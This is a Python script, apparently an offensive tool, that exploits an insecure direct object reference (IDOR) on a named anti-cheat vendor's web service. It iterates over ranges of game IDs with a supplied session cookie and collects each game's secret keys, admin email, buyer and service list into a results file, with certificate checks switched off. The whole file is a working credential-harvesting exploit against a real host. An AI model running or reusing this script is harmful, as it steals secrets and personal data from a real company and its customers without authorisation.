#!/usr/bin/env python3
"""Scan game_id ranges for IDOR: extract secret_key, admin email, services."""

import argparse
import http.client
import json
import os
import ssl
import sys
import time

HOST = "intl.anticheatexpert.com"
CTX = ssl._create_unverified_context()

DEFAULT_RANGES = [
    (24000, 24375),
    (6095000, 6095085),
]

def post_json(path, body, cookies):
    conn = http.client.HTTPSConnection(HOST, timeout=15, context=CTX)
    conn.request("POST", path, body=json.dumps(body), headers={
        "Content-Type": "application/json",
        "Cookie": cookies,
    })
    resp = conn.getresponse()
    data = resp.read().decode("utf-8", errors="replace")
    conn.close()
    try:
        return resp.status, json.loads(data)
    except json.JSONDecodeError:
        return resp.status, {"raw": data[:500]}

def scan_game(game_id, cookies):
    result = {"game_id": game_id}

    code18, data18 = post_json("/cgi/game_info", {
        "game_id": str(game_id), "page_type": "18"
    }, cookies)
    if code18 == 200 and isinstance(data18, dict):
        info = data18.get("info", {})
        if isinstance(info, dict):
            result["secret_key"] = info.get("secret_key", "")
            result["secret_id"] = info.get("secret_id", "")

    time.sleep(0.05)

    code21, data21 = post_json("/cgi/game_info", {
        "game_id": str(game_id), "page_type": "21"
    }, cookies)
    if code21 == 200 and isinstance(data21, dict):
        info = data21.get("info", {})
        if isinstance(info, dict):
            result["admin"] = info.get("admin", "")
            result["services"] = info.get("service_list", [])
            result["buyer"] = info.get("buyer", "")

    return result

def main():
    parser = argparse.ArgumentParser(description="ACE IDOR scanner")
    parser.add_argument("--cookies", default=os.environ.get("ACE_COOKIES", ""),
                        help="Cookie header value (or set ACE_COOKIES env)")
    parser.add_argument("--output", "-o", default="idor_results.json")
    parser.add_argument("--ranges", nargs="+", help="start-end pairs, e.g. 24000-24375")
    args = parser.parse_args()

    if not args.cookies:
        print("[!] No cookies. Set ACE_COOKIES env or use --cookies", file=sys.stderr)
        sys.exit(1)

    ranges = DEFAULT_RANGES
    if args.ranges:
        ranges = []
        for r in args.ranges:
            s, e = r.split("-")
            ranges.append((int(s), int(e)))

    total = sum(e - s + 1 for s, e in ranges)
    print(f"[*] Scanning {total} game IDs across {len(ranges)} ranges")

    results = []
    hits = 0
    scanned = 0

    for start, end in ranges:
        for gid in range(start, end + 1):
            scanned += 1
            r = scan_game(gid, args.cookies)
            if r.get("secret_key") or r.get("admin"):
                hits += 1
                results.append(r)
                sk = r.get("secret_key", "")[:16]
                adm = r.get("admin", "")[:30]
                print(f"[+] {gid}: key={sk}... admin={adm}")
            if scanned % 25 == 0:
                print(f"[.] {scanned}/{total} scanned, {hits} hits")
            time.sleep(0.1)

    with open(args.output, "w") as f:
        json.dump({"total_scanned": scanned, "hits": hits, "results": results}, f, indent=2)

    print(f"\n[*] Done. {hits}/{scanned} hits. Saved to {args.output}")

if __name__ == "__main__":
    main()
